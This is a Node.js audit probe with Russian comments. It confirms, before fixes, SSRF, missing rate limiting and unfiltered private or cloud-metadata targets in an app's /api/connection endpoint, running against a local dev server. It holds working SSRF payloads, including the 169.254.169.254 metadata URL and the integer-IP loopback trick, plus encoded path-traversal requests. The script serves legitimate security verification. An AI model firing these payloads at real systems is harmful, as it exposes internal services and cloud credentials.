#!/usr/bin/env node
/**
 * Pre-fix evidence probe — итерация #34 «Публичный контур».
 * Цель: документально подтвердить (до фиксов) три подозрения из аудита
 * публичного развертывания:
 *   P1. SSRF: POST /api/connection заставляет СЕРВЕР идти по пользовательскому
 *       URL — включая петлю (http://127.0.0.1:PORT) и целочисленную запись IP.
 *   P2. Rate-limit отсутствует: N быстрых POST /api/connection не встречают 429.
 *   P3. Cloud-metadata/приватные диапазоны не фильтруются вовсе.
 * Запускается ТОЛЬКО против локального dev :3000; слушатель на 127.0.0.1:9999
 * отвечает валидным /api/system/info и логирует все пришедшие пути.
 */
import { createServer } from "node:http";

const BASE = process.argv[2] ?? "http://localhost:3000";
const hits = [];

const listener = createServer((req, res) => {
  hits.push(`${req.method} ${req.url}`);
  if (req.url === "/api/system/info") {
    res.writeHead(200, { "content-type": "application/json" });
    res.end(JSON.stringify({ grocy_version: { Version: "probe-1.0" } }));
    return;
  }
  res.writeHead(404, { "content-type": "application/json" });
  res.end(JSON.stringify({ error: "not found" }));
});

await new Promise((r) => listener.listen(9999, "127.0.0.1", r));

let cookie = "";
async function post(url) {
  const res = await fetch(`${BASE}/api/connection`, {
    method: "POST",
    headers: { "content-type": "application/json", ...(cookie ? { cookie } : {}) },
    body: JSON.stringify({ url }),
  });
  const sc = res.headers.getSetCookie?.() ?? [];
  for (const c of sc) {
    const [pair] = c.split(";");
    if (pair.startsWith("pantrify-conn=")) cookie = pair;
  }
  return { status: res.status, body: await res.text() };
}

async function get(path) {
  const res = await fetch(`${BASE}${path}`, { headers: cookie ? { cookie } : {} });
  return { status: res.status, xt: res.headers.get("x-grocy-status") };
}

console.log("= P1a: SSRF на петлю (127.0.0.1:9999) =");
const p1a = await post("http://127.0.0.1:9999");
console.log("POST /api/connection ->", p1a.status, p1a.body.slice(0, 120));

console.log("\n= P1b: SSRF через целочисленную запись IP (2130706433 = 127.0.0.1) =");
const p1b = await post("http://2130706433:9999");
console.log("POST /api/connection ->", p1b.status, p1b.body.slice(0, 120));

console.log("\n= P3: приватные/метаданные цели (без DNS-резолва — статус попытки) =");
for (const u of ["http://169.254.169.254/latest/meta-data/", "http://10.0.0.1/", "http://192.168.1.1/", "http://[::1]:9999/"]) {
  const r = await post(u);
  console.log(`  ${u} -> ${r.status} ${r.body.slice(0, 80)}`);
}

console.log("\n= P2: rate-limit (15 быстрых POST) =");
const codes = [];
for (let i = 0; i < 15; i++) {
  const r = await post("http://127.0.0.1:9999");
  codes.push(r.status);
}
console.log("  статусы:", codes.join(","), "· 429:", codes.filter((c) => c === 429).length);

console.log("\n= Namespace-escape: что реально прилетает в listener (с cookie) =");
for (const p of ["/api/grocy/system/info", "/api/grocy/%2e%2e/system/info", "/api/grocy/%2e%2e/%2e%2e/system/info", "/api/grocy/x/%2e%2e/system/info"]) {
  const r = await get(p);
  console.log(`  GET ${p} -> ${r.status} (x-grocy-status: ${r.xt ?? "—"})`);
}

console.log("\n= Все попадания в слушатель (доказательство SSRF) =");
for (const h of hits) console.log("  HIT:", h);

// cleanup: разорвать подключение
await fetch(`${BASE}/api/connection`, { method: "DELETE", headers: { cookie } });
listener.close();
console.log("\nИтог: listener-hit =", hits.length > 0 ? "SSRF ПОДТВЕРЖДЁН" : "не подтверждён");
process.exit(0);
